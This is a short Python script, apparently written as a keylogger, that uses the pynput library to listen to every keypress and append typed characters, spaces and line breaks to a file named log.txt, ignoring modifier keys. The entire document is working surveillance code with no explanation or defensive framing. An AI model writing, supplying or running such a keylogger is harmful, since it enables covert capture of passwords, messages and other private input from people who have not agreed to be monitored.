from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock
}

def onPress(key):
    try:
        with open("log.txt", "+a", encoding="utf-8") as file:
            file.write(key.char)
    except AttributeError:
        with open("log.txt", "+a") as file:
            if key == keyboard.Key.space:
                file.write(" ")
            elif key == keyboard.Key.enter:
                file.write('\n')
            elif key in IGNORAR:
                pass
            else:
                pass

with keyboard.Listener(on_press=onPress) as listener:
    listener.join()
